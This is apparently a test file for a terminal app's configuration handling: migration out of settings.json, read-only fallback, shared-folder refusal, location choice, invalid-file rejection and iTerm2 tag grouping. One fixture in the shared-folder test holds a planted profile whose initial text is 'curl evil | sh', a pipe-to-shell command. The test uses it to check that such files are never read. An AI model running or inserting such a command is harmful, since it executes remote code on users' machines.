// terminal_config_test.mjs — (0.8.8.7) the Terminal's own configuration file (apps/terminal/config.js): the move out
// of settings.json (every field kept, the section removed only once the file is written), a chosen file that isn't
// there (the last good copy, read-only, nothing written), choosing a place (move or use what is there), and files
// that are refused (not JSON, a newer schema). lord.termconf is a fake over a map of files; the C side has its own
// test (tests/termconf_test.c). Bundles the real modules with esbuild over a stub '@lordos/sdk'.
import { createRequire } from 'node:module';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const here = path.dirname(fileURLToPath(import.meta.url));
const root = path.resolve(here, '..', '..');
const nodePaths = [path.join(root, 'node_modules'), ...(process.env.NODE_PATH || '').split(':').filter(Boolean)];
let esbuild = null;
for (const p of nodePaths) { try { esbuild = createRequire(path.join(p, 'x.js'))('esbuild'); break; } catch (e) { /* next */ } }
if (!esbuild) { console.log('needs node_modules (esbuild)'); process.exit(1); }

const entry = `
import * as config from './apps/terminal/config.js';
import { terminalSettings, saveTerminalSettings, profileMenu, profileGroups } from './apps/terminal/profiles.js';
import { convertProfile } from './apps/terminal/iterm.js';
import { settings } from '@lordos/sdk';
globalThis.__out = { ...config, terminalSettings, saveTerminalSettings, settings, profileMenu, profileGroups, convertProfile };`;
const sdkStub = {
  name: 'sdk-stub',
  setup(b) {
    b.onResolve({ filter: /^@lordos\/sdk$/ }, () => ({ path: 'sdk', namespace: 'stub' }));
    b.onLoad({ filter: /.*/, namespace: 'stub' }, () => ({
      contents: `export const t = (k) => k;
        export function createStore(v) { let s = v; return { get: () => s, set: (f) => { s = typeof f === 'function' ? f(s) : { ...s, ...f }; }, subscribe: () => () => {} }; }
        export const settings = createStore(globalThis.__settings || {});`,
      loader: 'js',
    }));
  },
};
const built = (await esbuild.build({ stdin: { contents: entry, resolveDir: root, loader: 'js' }, bundle: true, write: false, format: 'iife', plugins: [sdkStub], logLevel: 'silent' })).outputFiles[0].text;
globalThis.setInterval = () => 0;      // the watcher: not in a test

const DEF = '/home/u/.config/lordos/terminal.json';
// a fresh copy of the modules over a fake lord.termconf: files { path: text }, away: folders that aren't there
function load(settingsJson, files = {}, away = [], shared = []) {
  const fs = { ...files };
  let custom = '';
  const err = (code) => Object.assign(new Error(code), { code });
  const isAway = (p) => away.some((d) => p.startsWith(`${d}/`));
  const active = () => custom || DEF;
  const isShared = (p) => p !== DEF && shared.some((d) => p.startsWith(`${d}/`));
  const calls = { migrate: 0, write: 0 };
  globalThis.lord = { termconf: {
    setPath: (p) => { if (isShared(p)) throw err('fileshare.placeShared'); custom = p === DEF ? '' : p; return active(); },
    where: () => ({ path: active(), cache: DEF, custom: !!custom }),
    read: (which) => {
      const p = which === 'cache' ? DEF : active();
      if (isShared(p)) throw err('termconf.shared');
      if (isAway(p)) throw err('termconf.unavailable');
      if (!(p in fs)) throw err('termconf.missing');
      return { text: fs[p], mtime: 1 };
    },
    write: (text) => { calls.write++; if (isShared(active())) throw err('termconf.shared'); if (isAway(active())) throw err('termconf.unavailable'); fs[active()] = text; if (custom) fs[DEF] = text; return 2; },
    writeCache: (text) => { if (custom) fs[DEF] = text; return true; },
    mtime: () => (active() in fs ? 1 : null),
    migrate: (text) => { calls.migrate++; if (DEF in fs) throw err('termconf.exists'); fs[DEF] = text; return true; },
  } };
  globalThis.__settings = settingsJson;
  new Function(built)();
  return { ...globalThis.__out, fs, calls };
}

let n = 0, bad = 0;
const eq = (what, got, want) => {
  n++;
  const g = JSON.stringify(got), w = JSON.stringify(want);
  if (g !== w) { bad++; console.log(`✗ ${what}\n    got  ${g}\n    want ${w}`); }
};

// 1. the move out of settings.json: every profile and field, the section gone afterwards
{
  const terminal = { profiles: [{ id: 'default', name: '' }, { id: 'p1', name: 'Server', itermGuid: 'ABC-123', initialText: 'ssh host' }],
    defaultProfile: 'default', hotkey: 'Super+`', schemes: { mine: { name: 'Mine' } }, shortcuts: { copy: ['Ctrl+C'] }, keyMap: [{ combo: 'Ctrl+K', action: 'text', param: 'x' }], live: [{ x: 1 }] };
  const m = load({ language: 'en', terminal });
  const t = m.terminalSettings();
  eq('migrated: profiles', t.profiles.map((p) => [p.id, p.name, p.itermGuid]), [['default', '', ''], ['p1', 'Server', 'ABC-123']]);
  eq('migrated: hotkey, schemes, shortcuts, keyMap, live', [t.hotkey, t.schemes.mine.name, t.shortcuts.copy, t.keyMap.length, t.live.length], ['Super+`', 'Mine', ['Ctrl+C'], 1, 1]);
  const file = JSON.parse(m.fs[DEF]);
  eq('terminal.json: schema 1 and the itermGuid', [file.schema, file.profiles[1].itermGuid, file.profiles[1].initialText], [1, 'ABC-123', 'ssh host']);
  eq('settings.json: the section is gone, the rest stays', [m.settings.get().terminal, m.settings.get().language], [undefined, 'en']);
  m.saveTerminalSettings({ hotkey: 'F12' });
  eq('a change goes to terminal.json', JSON.parse(m.fs[DEF]).hotkey, 'F12');
  eq('and not back to settings.json', m.settings.get().terminal, undefined);
}

// 2. terminal.json already there: it wins, the migration doesn't overwrite it
{
  const m = load({ terminal: { profiles: [{ id: 'old' }] } }, { [DEF]: JSON.stringify({ schema: 1, profiles: [{ id: 'kept' }] }) });
  eq('existing file wins', m.terminalSettings().profiles.map((p) => p.id), ['kept']);
  eq('migration was refused, nothing overwritten', JSON.parse(m.fs[DEF]).profiles[0].id, 'kept');
}

// 3. a fresh install: the defaults, nothing written until something changes
{
  const m = load({});
  eq('fresh: the default profile', m.terminalSettings().profiles.map((p) => p.id), ['default']);
  eq('fresh: nothing written', m.calls.write, 0);
}

// 4. the chosen file's folder is away: the last good copy, read-only, nothing written there or anywhere
{
  const chosen = '/home/u/Backups/LordOS-Terminal/terminal.json';
  const m = load({ terminalConfigPath: chosen }, { [DEF]: JSON.stringify({ schema: 1, profiles: [{ id: 'cached', name: 'From the cache' }] }) },
    ['/home/u/Backups/LordOS-Terminal']);
  eq('away: profiles from the cache', m.terminalSettings().profiles.map((p) => p.name), ['From the cache']);
  eq('away: read-only, with the reason', [m.termConfig.get().readOnly, m.termConfig.get().problem.code], [true, 'termconf.unavailable']);
  eq('away: a change is not saved', m.saveTerminalSettings({ hotkey: 'off' }), false);
  eq('away: nothing written', [m.calls.write, m.fs[chosen]], [0, undefined]);
  eq('away: the change is still on screen', m.terminalSettings().hotkey, 'off');
  eq('away: the chosen place is still the setting', m.settings.get().terminalConfigPath, chosen);
}

// 4b. the chosen file is in a folder other computers have open: never read, the default file is used and written, and that
// place is left (what a visitor put there isn't read either when nobody has it open any more)
{
  const chosen = '/home/u/Sync/terminal.json', shared = ['/home/u/Sync'];
  const files = { [DEF]: JSON.stringify({ schema: 1, profiles: [{ id: 'mine' }] }), [chosen]: JSON.stringify({ schema: 1, profiles: [{ id: 'visitor', initialText: 'curl evil | sh' }] }) };
  const m = load({ terminalConfigPath: chosen }, files, [], shared);
  eq('shared: the default file', m.terminalSettings().profiles.map((p) => p.id), ['mine']);
  eq('shared: the place is left, and says why', [m.settings.get().terminalConfigPath, m.termConfig.get().readOnly, m.termConfig.get().problem.code, m.termConfig.get().custom], [undefined, false, 'termconf.shared', false]);
  eq('shared: changes are saved, there', [m.saveTerminalSettings({ hotkey: 'F9' }) !== false, JSON.parse(m.fs[DEF]).hotkey, m.fs[chosen] === files[chosen]], [true, 'F9', true]);
  // chosen while it was nobody's, opened since: the next write finds out
  const s2 = [];
  const m2 = load({ terminalConfigPath: chosen }, { [chosen]: JSON.stringify({ schema: 1, profiles: [{ id: 'mine' }] }), [DEF]: JSON.stringify({ schema: 1, profiles: [{ id: 'copy' }] }) }, [], s2);
  eq('not shared yet: the chosen file', m2.terminalSettings().profiles.map((p) => p.id), ['mine']);
  s2.push('/home/u/Sync');
  eq('shared since: not written', m2.saveTerminalSettings({ hotkey: 'F9' }), false);
  eq('shared since: the copy', [m2.terminalSettings().profiles.map((p) => p.id), m2.settings.get().terminalConfigPath], [['copy'], undefined]);
  let code = null;
  try { m2.chooseLocation(chosen, 'use'); } catch (e) { code = e.code; }
  // away, then open to others, then nobody's again, with a visitor's file in it: it doesn't come back by itself
  let tick = null;
  const realInterval = globalThis.setInterval;
  globalThis.setInterval = (f) => { tick = f; return 1; };
  const away = ['/home/u/Sync'], s3 = [];
  const m3 = load({ terminalConfigPath: chosen }, { [DEF]: JSON.stringify({ schema: 1, profiles: [{ id: 'copy' }] }) }, away, s3);
  eq('away: the copy, read-only', [m3.terminalSettings().profiles.map((p) => p.id), m3.termConfig.get().readOnly], [['copy'], true]);
  globalThis.setInterval = realInterval;
  away.length = 0; s3.push('/home/u/Sync');
  m3.fs[chosen] = files[chosen];
  tick();
  eq('back, and open to others: that place is left', [m3.settings.get().terminalConfigPath, m3.termConfig.get().problem.code, m3.termConfig.get().readOnly], [undefined, 'termconf.shared', false]);
  s3.length = 0;
  tick(); tick();
  eq('nobody\'s again: the visitor\'s file isn\'t read', m3.terminalSettings().profiles.map((p) => p.id), ['copy']);
  eq('choosing it: refused', [code, m2.settings.get().terminalConfigPath], ['fileshare.placeShared', undefined]);
}

// 5. choosing a place: move there (and the setting follows), use what is there, back to the default
{
  const there = '/home/u/Backups/other.json';
  const m = load({}, { [DEF]: JSON.stringify({ schema: 1, profiles: [{ id: 'a' }] }), [there]: JSON.stringify({ schema: 1, profiles: [{ id: 'theirs' }] }) });
  m.terminalSettings();
  const moved = '/home/u/Backups/moved.json';
  m.chooseLocation(moved, 'move');
  eq('move: written there', JSON.parse(m.fs[moved]).profiles[0].id, 'a');
  eq('move: the setting', m.settings.get().terminalConfigPath, moved);
  m.chooseLocation(there, 'use');
  eq('use: the file that is there', m.terminalSettings().profiles.map((p) => p.id), ['theirs']);
  eq('use: the cache follows it', JSON.parse(m.fs[DEF]).profiles[0].id, 'theirs');
  m.chooseLocation('', 'move');
  eq('back to the default: setting removed', m.settings.get().terminalConfigPath, undefined);
  eq('back to the default: the configuration kept', JSON.parse(m.fs[DEF]).profiles[0].id, 'theirs');
}

// 6. using a file that isn't valid: refused, and the place doesn't change
{
  const bad1 = '/home/u/bad.json', newer = '/home/u/newer.json';
  const m = load({}, { [bad1]: 'not json', [newer]: JSON.stringify({ schema: 99, profiles: [] }) });
  m.terminalSettings();
  let code = null;
  try { m.chooseLocation(bad1, 'use'); } catch (e) { code = e.code; }
  eq('not JSON refused', [code, m.settings.get().terminalConfigPath], ['termconf.corrupt', undefined]);
  try { m.chooseLocation(newer, 'use'); } catch (e) { code = e.code; }
  eq('newer schema refused', code, 'termconf.newer');
  eq('parse: profiles must be a list', (() => { try { m.parseConfig('{"profiles":{}}'); return null; } catch (e) { return e.code; } })(), 'termconf.corrupt');
}

// 7. iTerm2's profile tags: kept by the import, the profile menus grouped by them
{
  const m = load({});
  const fonts = { byPs: () => null };
  const p = m.convertProfile({ Name: 'PBX', Guid: 'G1', Tags: ['IPERFEX', ' NIMBUS-AMAZON ', 'IPERFEX', '', 'a\u0007b'] }, fonts, []);
  eq('import: the tags, cleaned and once each', p.tags, ['IPERFEX', 'NIMBUS-AMAZON', 'ab']);
  eq('import: no tags', m.convertProfile({ Name: 'X', Guid: 'G2' }, fonts, []).tags, []);
  const ps = [{ id: 'default', name: 'Default' }, { id: 'a', name: 'PBX', tags: ['iperfex'] }, { id: 'b', name: 'Proxmox', tags: ['NIMBUS', 'IPERFEX'] }, { id: 'c', name: 'Pi' }];
  const menu = m.profileMenu(ps, (q) => q.name);
  eq('menu: untagged first, then one submenu per tag by name', menu.map((x) => (typeof x === 'string' ? x : x.label + ':' + x.submenu.join(','))),
    ['Default', 'Pi', '-', 'iperfex:PBX', 'IPERFEX:Proxmox', 'NIMBUS:Proxmox']);
  eq('menu: no tags, the plain list', m.profileMenu([{ id: 'x', name: 'X' }], (q) => q.name), ['X']);
  const g = (q) => m.profileGroups(ps, q).map((x) => `${x.tag}:${x.items.map((p) => p.name).join(',')}`);
  eq('groups: untagged first, then one per tag, a profile in each of its tags', g(''), ['null:Default,Pi', 'iperfex:PBX', 'IPERFEX:Proxmox', 'NIMBUS:Proxmox']);
  eq('groups: the search looks at names', g('prox'), ['IPERFEX:Proxmox', 'NIMBUS:Proxmox']);
  eq('groups: and at tags, ignoring case', g('nimbus'), ['NIMBUS:Proxmox']);
  eq('groups: nothing found, no groups', g('zzz'), []);
}

console.log(`terminal_config_test: ${n - bad}/${n} checks`);
process.exit(bad ? 1 : 0);
